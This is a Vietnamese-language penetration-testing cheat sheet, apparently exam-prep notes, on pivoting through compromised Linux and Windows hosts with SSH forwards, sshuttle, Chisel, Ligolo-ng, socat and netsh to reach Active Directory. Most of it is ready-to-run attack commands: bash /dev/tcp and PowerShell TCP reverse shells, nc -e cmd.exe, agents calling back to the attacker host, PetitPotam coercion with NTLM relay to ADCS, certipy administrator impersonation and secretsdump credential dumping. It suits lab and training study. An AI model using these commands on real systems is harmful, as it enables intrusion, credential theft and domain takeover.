# 14. TUNNEL SSH & KẾT NỐI LINUX -> AD

> Mục tiêu: sau khi chiếm được máy (Linux/Windows), dựng tunnel để:
> 1) Kali -> subnet nội bộ -> AD.
> 2) Reverse shell từ target về Kali qua pivot.
> 3) Chạy tool AD (nxc, impacket, certipy, bloodhound, evil-winrm, xfreerdp) qua tunnel.
>
> Công cụ: SSH (`-L`, `-R`, `-D`, `-J`, `ProxyCommand`), `sshuttle`, Chisel, Ligolo-ng, socat, proxychains, netsh (Windows).
>
> **Hướng dẫn cài đặt & dùng Chisel / SSH -D chi tiết: xem `16_CHISEL_VA_SSH_DYNAMIC.md`.**

## 1. Chọn công cụ nào?

| Tình huống | Công cụ khuyến nghị |
|---|---|
| Pivot Linux có SSH, muốn toàn subnet | **Ligolo-ng** hoặc `ssh -D` + proxychains / `sshuttle` |
| Pivot Linux có SSH, chỉ cần 1-2 port | `ssh -L` / `ssh -R` |
| Pivot Linux có SSH, cần SOCKS | `ssh -D 1080` |
| Pivot Linux có SSH, 2 lớp | `ssh -J` / `ProxyCommand` + `-D` chain |
| Pivot Windows, không SSH | Ligolo agent / Chisel / socat / netsh portproxy |
| Cần listener cho reverse shell/relay | Ligolo `listener_add`, `socat`, `ssh -R` |
| Cần scan toàn subnet nhanh | Ligolo (tun) > sshuttle > proxychains |
| Chỉ có 1 port (445/80/3389) | `ssh -L`, `socat`, Chisel `R:port` |

## 2. Chuẩn bị

```bash
source /home/kali/OnThi_2026/env.sh   # có sshpass, sshuttle, ligolo, chisel
```

SSH options nên dùng:

```bash
SSH_OPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10"
```

Nếu có mật khẩu và không muốn nhập:

```bash
sshpass -p '<PASS>' ssh $SSH_OPTS user@<PIVOT> ...
```

Nếu có key:

```bash
chmod 600 id_rsa
ssh -i id_rsa $SSH_OPTS user@<PIVOT> ...
```

## 3. SSH Local Port Forward (`-L`)

### 3.1 Công thức

```bash
ssh -L <LOCAL_BIND>:<LOCAL_PORT>:<TARGET_HOST>:<TARGET_PORT> user@<PIVOT> -N -f
```

- `<LOCAL_BIND>`: `127.0.0.1` (an toàn) hoặc `0.0.0.0` (nếu cần máy khác truy cập).
- `<TARGET_HOST>`: địa chỉ nhìn từ **pivot** (có thể là `127.0.0.1` nếu target chính là pivot).

### 3.2 Ví dụ thực tế

```bash
# SSH tới target qua pivot: localhost:2222 -> target:22
ssh -L 127.0.0.1:2222:<TARGET_IP>:22 user@<PIVOT> -N -f

# SMB tới Windows/DC
ssh -L 127.0.0.1:445:<WIN_IP>:445 user@<PIVOT> -N -f

# RDP tới Windows
ssh -L 127.0.0.1:3389:<WIN_IP>:3389 user@<PIVOT> -N -f

# WinRM tới Windows
ssh -L 127.0.0.1:5985:<WIN_IP>:5985 user@<PIVOT> -N -f

# LDAP/Kerberos/SMB tới DC
ssh -L 127.0.0.1:389:<DC_IP>:389 \
    -L 127.0.0.1:88:<DC_IP>:88 \
    -L 127.0.0.1:445:<DC_IP>:445 \
    -L 127.0.0.1:3389:<DC_IP>:3389 \
    user@<PIVOT> -N -f

# ADCS Web Enrollment
ssh -L 127.0.0.1:80:<CA_IP>:80 -L 127.0.0.1:443:<CA_IP>:443 user@<PIVOT> -N -f

# Jenkins / Tomcat / web nội bộ
ssh -L 127.0.0.1:8080:<WEB_IP>:8080 user@<PIVOT> -N -f
```

### 3.3 Dùng sau khi forward

```bash
# SMB
nxc smb 127.0.0.1 -u user -p pass
smbclient -L //127.0.0.1 -U user%pass

# LDAP
ldapsearch -x -H ldap://127.0.0.1 -D "user@domain" -w pass -b "DC=domain,DC=local"

# RDP
xfreerdp3 /v:127.0.0.1:3389 /u:user /p:pass /cert:ignore +clipboard

# WinRM
evil-winrm -i 127.0.0.1 -u user -p pass

# Web
curl -s http://127.0.0.1:8080/
```

**Lưu ý với AD:** Kerberos dùng tên miền (SPN), không chỉ IP. Thêm vào `/etc/hosts` (nếu có quyền):

```bash
echo "127.0.0.1 dc.<DOMAIN> <DOMAIN>" | sudo tee -a /etc/hosts
```

Sau đó dùng `-dc-ip 127.0.0.1` hoặc `-dc-host dc.<DOMAIN>` tùy tool.

## 4. SSH Remote Port Forward (`-R`)

Dùng để đưa reverse shell/relay từ target về Kali qua pivot.

### 4.1 Công thức

```bash
# Trên Kali: mở port trên pivot, forward về Kali:LPORT
ssh -R <REMOTE_BIND>:<REMOTE_PORT>:127.0.0.1:<LPORT> user@<PIVOT> -N -f
```

- Mặc định sshd trên pivot chỉ bind `127.0.0.1`. Nếu muốn target khác truy cập, cần `GatewayPorts yes` trong `/etc/ssh/sshd_config` của pivot (hoặc dùng `-R 0.0.0.0:...` nếu được phép).
- Nếu không có `GatewayPorts`, dùng `socat` trên pivot để mở 0.0.0.0 -> 127.0.0.1:

```bash
# Trên pivot
socat TCP-LISTEN:4444,fork TCP:127.0.0.1:4444 &
```

### 4.2 Ví dụ reverse shell

```bash
# Kali
nc -lvnp 4444
sshpass -p '<PASS>' ssh $SSH_OPTS -R 0.0.0.0:4444:127.0.0.1:4444 user@<PIVOT> -N -f

# Target (Linux) gọi về pivot
bash -c 'bash -i >& /dev/tcp/<PIVOT_IP>/4444 0>&1'
```

Nếu `GatewayPorts` bị tắt:

```bash
# Kali
sshpass -p '<PASS>' ssh $SSH_OPTS -R 4444:127.0.0.1:4444 user@<PIVOT> -N -f
# Pivot
socat TCP-LISTEN:4444,fork TCP:127.0.0.1:4444 &
```

### 4.3 Relay NTLM/ADCS qua pivot

```bash
# Kali: relay listener 445 trên Kali
impacket-ntlmrelayx -t http://<CA_IP>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support

# Kali: mở 445 trên pivot trỏ về Kali:445
sshpass -p '<PASS>' ssh $SSH_OPTS -R 0.0.0.0:445:127.0.0.1:445 user@<PIVOT> -N -f
# hoặc trên pivot: socat TCP-LISTEN:445,fork TCP:<KALI>:445 &
# hoặc Ligolo: listener_add --addr 0.0.0.0:445 --to 127.0.0.1:445 --tcp
```

Sau đó coerce DC về `LISTENER=<PIVOT_IP>`.

## 5. SSH Dynamic SOCKS (`-D`)

```bash
ssh -D 1080 -N -f user@<PIVOT>
# hoặc có key
ssh -i id_rsa -D 1080 -N -f user@<PIVOT>
```

Cấu hình proxychains:

```bash
sudo tee /etc/proxychains4.conf >/dev/null <<'EOF'
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000
[ProxyList]
socks5 127.0.0.1 1080
EOF
```

Dùng:

```bash
proxychains4 -q nmap -sT -Pn -p 22,80,445,3389,5985 <TARGET>
proxychains4 -q nxc smb <TARGET> -u user -p pass
proxychains4 -q impacket-secretsdump domain/user:pass@<TARGET>
proxychains4 -q evil-winrm -i <TARGET> -u user -p pass
proxychains4 -q xfreerdp3 /v:<TARGET> /u:user /p:pass /cert:ignore
proxychains4 -q certipy-ad find -u user@domain -p pass -dc-ip <DC>
proxychains4 -q bloodhound-python -u user -p pass -d domain -ns <DC> -c All
```

**Lưu ý:** `nmap` qua proxychains chỉ dùng `-sT`, không `-sS`, không UDP, không `-O`.

## 6. SSH 2 lớp: ProxyJump / ProxyCommand

### 6.1 ProxyJump (`-J`)

```bash
ssh -J user1@<PIVOT1> user2@<PIVOT2>
ssh -J user1@<PIVOT1> -D 1080 -N -f user2@<PIVOT2>
scp -J user1@<PIVOT1> file user2@<PIVOT2>:/tmp/
```

### 6.2 ProxyCommand + SOCKS chain

```bash
# Lớp 1
ssh -D 1080 -N -f user1@<PIVOT1>

# Lớp 2: dùng pivot1 làm jump, mở SOCKS 1081
ssh -o ProxyCommand="ssh -W %h:%p user1@<PIVOT1>" -D 1081 -N -f user2@<PIVOT2>

# Nếu cần mật khẩu tự động:
sshpass -p 'pass1' ssh -o StrictHostKeyChecking=no \
  -o ProxyCommand="sshpass -p 'pass1' ssh -W %h:%p user1@<PIVOT1>" \
  -D 1081 -N -f user2@<PIVOT2>
```

`/etc/proxychains4.conf`:

```
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
socks5 127.0.0.1 1081
```

### 6.3 ProxyCommand dùng nc (khi không có ssh trên pivot1)

```bash
ssh -o ProxyCommand="nc <PIVOT1> <PIVOT2_SSH_PORT>" user2@<PIVOT2> -D 1080 -N -f
```

## 7. sshuttle

Chuyển toàn bộ subnet qua SSH (giống VPN), cần quyền root để tạo iptables.

```bash
sudo sshuttle -r user@<PIVOT> 10.10.10.0/24 -x 10.10.10.1
# hoặc toàn bộ
sudo sshuttle -r user@<PIVOT> 0.0.0.0/0
# có key
sudo sshuttle -r user@<PIVOT> --ssh-cmd "ssh -i /home/kali/id_rsa" 10.10.10.0/24
```

Sau đó dùng tool trực tiếp (không cần proxychains):

```bash
nmap -Pn -n -p- 10.10.10.20
nxc smb 10.10.10.20 -u user -p pass
```

Nếu không có `sudo`, dùng Ligolo/Chisel/`ssh -D`.

## 8. Chisel / Ligolo-ng nhắc nhanh

### Chisel reverse SOCKS

```bash
# Kali
chisel server -p 8000 --reverse --socks5
# Pivot Linux/Windows
chisel client <KALI>:8000 R:socks
# -> SOCKS 127.0.0.1:1080
```

### Chisel forward port

```bash
# Pivot
chisel client <KALI>:8000 R:4445:<TARGET>:445
# -> Kali:4445 -> target:445
```

### Ligolo-ng

```bash
# Kali
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up
ligolo-proxy -selfcert -laddr 0.0.0.0:11601
# Pivot
./agent-linux -connect <KALI>:11601 -ignore-cert -retry &
# Ligolo: session -> 1 -> ifconfig -> start
sudo ip route add 10.10.10.0/24 dev ligolo
# Listener
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
```

Ligolo là lựa chọn tốt nhất cho subnet 2 lớp; SSH/Chisel dùng khi không có quyền tạo tun hoặc chỉ cần 1 port.

## 9. socat (1 port, không cần SSH)

Trên pivot Linux:

```bash
# Mở 0.0.0.0:4444 -> Kali:4444
socat TCP-LISTEN:4444,fork TCP:<KALI>:4444 &

# Mở 0.0.0.0:445 -> target:445
socat TCP-LISTEN:445,fork TCP:<TARGET>:445 &

# Relay ligolo agent
socat TCP-LISTEN:11601,fork TCP:<KALI>:11601 &
```

Trên Windows:

```cmd
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=<KALI> connectport=4444
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=445 connectaddress=<TARGET> connectport=445
netsh interface portproxy show all
```

## 10. Kết nối Linux -> AD: DNS, Kerberos, tool

### 10.1 DNS / hosts

Nếu có quyền:

```bash
echo "nameserver <DC_IP>" | sudo tee /etc/resolv.conf
echo "<DC_IP> dc.<DOMAIN> <DOMAIN>" | sudo tee -a /etc/hosts
```

Nếu không có quyền, dùng tham số:

- `nxc --dns-server <DC_IP>`
- `certipy-ad ... -dc-ip <DC_IP> -ns <DC_IP>`
- `bloodhound-python ... -ns <DC_IP>`
- `impacket-* ... -dc-ip <DC_IP>`
- `proxychains` với `proxy_dns` (DNS đi qua SOCKS).

### 10.2 Đồng bộ giờ (Kerberos)

```bash
sudo ntpdate <DC_IP> 2>/dev/null || sudo rdate -n <DC_IP>
date -u
```

Nếu không có quyền root, dùng `faketime` (đã cài trong `tools/bin`):

```bash
source /home/kali/OnThi_2026/env.sh
faketime '+1 hour' nxc smb <DC> -u <USER> -p <PASS>
faketime '-10 minutes' certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC>
```

`impacket`/`certipy` sẽ báo `KRB_AP_ERR_SKEW` nếu lệch > 5 phút; điều chỉnh `faketime` cho tới khi hết lỗi.

### 10.3 Kerberos ccache

```bash
impacket-getTGT <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
export KRB5CCNAME=<USER>.ccache
nxc smb <DC> -u <USER> -p '' -k --use-kcache
impacket-psexec -k -no-pass <DOMAIN>/<USER>@<TARGET>
```

### 10.4 AD tool qua tunnel

```bash
# SMB/LDAP
proxychains4 -q nxc smb <DC> -u <USER> -p <PASS>
proxychains4 -q nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers --pass-pol

# BloodHound
proxychains4 -q bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC> -c All

# ADCS
proxychains4 -q certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable -stdout
proxychains4 -q certipy-ad req -u <USER>@<DOMAIN> -p <PASS> -ca <CA> -template <TEMPLATE> -upn administrator@<DOMAIN> -dc-ip <DC>
proxychains4 -q certipy-ad auth -pfx administrator.pfx -dc-ip <DC>

# WinRM / RDP
proxychains4 -q evil-winrm -i <WIN_IP> -u <USER> -p <PASS>
proxychains4 -q xfreerdp3 /v:<WIN_IP> /u:<USER> /p:<PASS> /cert:ignore +clipboard

# Coerce + relay
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<PIVOT_IP> METHOD=PetitPotam
impacket-ntlmrelayx -t http://<CA_IP>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support
```

### 10.5 ESC8 qua 2 lớp (Linux pivot -> AD)

```text
Kali: ntlmrelayx lắng nghe 445
Kali: Ligolo listener_add --addr 0.0.0.0:445 --to 127.0.0.1:445 --tcp
Kali: coerce DC về LISTENER=<PIVOT_IP>
DC -> PIVOT:445 -> Ligolo -> Kali:445 -> ntlmrelayx -> CA/certsrv
```

Sau khi có `DC01.pfx`:

```bash
certipy-ad auth -pfx DC01.pfx -dc-ip <DC>
impacket-secretsdump -k -no-pass <DOMAIN>/DC01$@<DC> -just-dc
```

## 11. Bảng chọn tunnel theo đích

| Cần tới | Cách nhanh |
|---|---|
| SSH target sau pivot | `ssh -L 127.0.0.1:2222:target:22 pivot` -> `ssh -p 2222 user@127.0.0.1` |
| SMB/DC | `ssh -L 445:DC:445 pivot` hoặc Ligolo route |
| RDP | `ssh -L 3389:WIN:3389 pivot` hoặc `proxychains xfreerdp3` |
| WinRM | `ssh -L 5985:WIN:5985 pivot` hoặc `proxychains evil-winrm` |
| LDAP/Kerberos | `ssh -L 389:DC:389 -L 88:DC:88 pivot` + `/etc/hosts` |
| ADCS web | `ssh -L 80:CA:80 -L 443:CA:443 pivot` |
| Toàn subnet | Ligolo-ng / sshuttle / `ssh -D` + proxychains |
| Reverse shell | Ligolo listener / `ssh -R` + socat / Chisel `R:` |
| Relay NTLM | Ligolo listener 445 / `ssh -R 0.0.0.0:445` / socat |

## 12. Kiểm tra & xử lý lỗi

```bash
# Kiểm tra port local
ss -tlnp | grep -E '1080|1081|4444|445|3389'
# Kiểm tra kết nối
nc -zv 127.0.0.1 445
curl -s http://127.0.0.1:8080/
# Kiểm tra tunnel qua pivot
ssh -J user@<PIVOT> user@<PIVOT2> 'hostname; ip a'
```

| Lỗi | Xử lý |
|---|---|
| `ssh: connect to host ... Connection refused` | Kiểm tra IP/port, service SSH, firewall |
| `Permission denied (publickey,password)` | Dùng đúng user/key; `sshpass -p`; thử `ssh -v` |
| `channel 2: open failed` | Kiểm tra `AllowTcpForwarding`, `GatewayPorts` trên sshd pivot |
| `-R 0.0.0.0` không bind | Bật `GatewayPorts yes` hoặc dùng socat |
| `KRB_AP_ERR_SKEW` | Đồng bộ giờ với DC |
| `Cannot find KDC` | Thêm `/etc/hosts`/DNS, dùng `-dc-ip`, `-ns` |
| `proxychains` không kết nối | Kiểm tra SOCKS port, `strict_chain`, `proxy_dns` |
| `nmap` qua proxychains lỗi | Dùng `-sT -Pn`; hoặc Ligolo |
| Reverse shell không về | Kiểm tra listener, `LHOST` = IP pivot/tun, `socat`/Ligolo listener |
| 2 lớp không thông | Kiểm tra route/DNS ở từng lớp; dùng `ssh -J` hoặc Ligolo session 2 |

## 13. Reverse shell qua tunnel - tổng hợp

### Linux target

```bash
# Kali listener
nc -lvnp 4444
# Ligolo
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
# Target
bash -c 'bash -i >& /dev/tcp/<PIVOT_IP>/4444 0>&1'
# hoặc
bash -c 'bash -i >& /dev/tcp/<LIGOLO_TUN_IP>/4444 0>&1'
```

### Windows target

```cmd
C:\Windows\Temp\nc64.exe <PIVOT_IP> 4444 -e cmd.exe
```

```powershell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('<PIVOT_IP>',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($o2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
```

## 14. Ví dụ đầy đủ: DMZ Linux -> Internal Linux -> AD

```text
Kali 192.168.88.100
  DMZ Linux 192.168.88.132 (user1/pass1, SSH 22)
  Internal Linux 10.10.10.20 (user2/pass2, SSH 22)
  DC 10.10.20.10
```

### Cách 1: SSH 2 lớp + proxychains

```bash
source /home/kali/OnThi_2026/env.sh

# Lớp 1: SOCKS 1080 qua DMZ
sshpass -p 'pass1' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -D 1080 -N -f user1@192.168.88.132

# Lớp 2: SSH tới Internal qua DMZ, mở SOCKS 1081
sshpass -p 'pass2' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o ProxyCommand="sshpass -p 'pass1' ssh -o StrictHostKeyChecking=no -W %h:%p user1@192.168.88.132" \
  -D 1081 -N -f user2@10.10.10.20

# proxychains chain
sudo tee /etc/proxychains4.conf >/dev/null <<'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
socks5 127.0.0.1 1081
EOF

proxychains4 -q nmap -sT -Pn -p 88,389,445,3389,5985 10.10.20.10
proxychains4 -q nxc smb 10.10.20.10 -u user -p pass
proxychains4 -q certipy-ad find -u user@domain -p pass -dc-ip 10.10.20.10 -vulnerable
```

### Cách 2: Ligolo 2 session

```bash
# Kali
sudo ip tuntap add user kali mode tun ligolo 2>/dev/null || true
sudo ip link set ligolo up
ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# DMZ agent
# upload agent-linux -> chạy: ./agent-linux -connect 192.168.88.100:11601 -ignore-cert -retry &
# Ligolo: session 1 -> ifconfig -> start
sudo ip route add 10.10.10.0/24 dev ligolo

# Internal agent (10.10.10.20)
# upload agent-linux -> chạy: ./agent-linux -connect 192.168.88.100:11601 -ignore-cert -retry &
# Ligolo: session 2 -> ifconfig -> start
sudo ip route add 10.10.20.0/24 dev ligolo

nmap -Pn -n -p- --min-rate 2000 10.10.20.10
nxc smb 10.10.20.10 -u user -p pass
```

### Cách 3: SSH local forward tới DC

```bash
sshpass -p 'pass2' ssh -o StrictHostKeyChecking=no \
  -o ProxyCommand="sshpass -p 'pass1' ssh -W %h:%p user1@192.168.88.132" \
  -L 127.0.0.1:389:10.10.20.10:389 \
  -L 127.0.0.1:88:10.10.20.10:88 \
  -L 127.0.0.1:445:10.10.20.10:445 \
  -L 127.0.0.1:3389:10.10.20.10:3389 \
  -N -f user2@10.10.10.20

# /etc/hosts: 127.0.0.1 dc.domain.local domain.local
nxc smb 127.0.0.1 -u user -p pass
certipy-ad find -u user@domain.local -p pass -dc-ip 127.0.0.1 -vulnerable
```

## 14.5 Tunnel từ Windows pivot

Nếu máy pivot là Windows:

- Windows 10/11 có sẵn OpenSSH client (`ssh.exe`):

```cmd
ssh -L 127.0.0.1:445:<DC_IP>:445 user@<LINUX_PIVOT> -N
ssh -D 1080 -N user@<LINUX_PIVOT>
ssh -R 4444:127.0.0.1:4444 user@<LINUX_PIVOT> -N
```

- `plink.exe` (PuTTY) nếu có:

```cmd
plink.exe -ssh -L 127.0.0.1:445:<DC_IP>:445 user@<LINUX_PIVOT>
plink.exe -ssh -R 4444:127.0.0.1:4444 user@<LINUX_PIVOT>
```

- Không có SSH: dùng Ligolo `agent.exe` hoặc Chisel `chisel.exe client ... R:socks`.
- `netsh interface portproxy` để relay 1 port (xem mục 9).
- `nc64.exe -lvnp 4444` để nhận shell; `certutil`/`powershell iwr` để tải tool.

## 15. Ghi nhớ

- Luôn `source env.sh` để có `sshpass`, `sshuttle`, `ligolo-proxy`, `chisel`, `adb`.
- Luôn kiểm tra `ip a`/`ipconfig` sau mỗi shell.
- Luôn có listener đúng phía; nếu target không gọi được Kali -> listener trên pivot/Ligolo.
- Với AD: DNS + time sync + `-dc-ip`/`-ns` là bắt buộc.
- Dọn tunnel khi xong: `pkill -f "ssh -D"`, `pkill -f "ssh -L"`, `pkill -f "ssh -R"`; xóa route `sudo ip route del ... dev ligolo`.
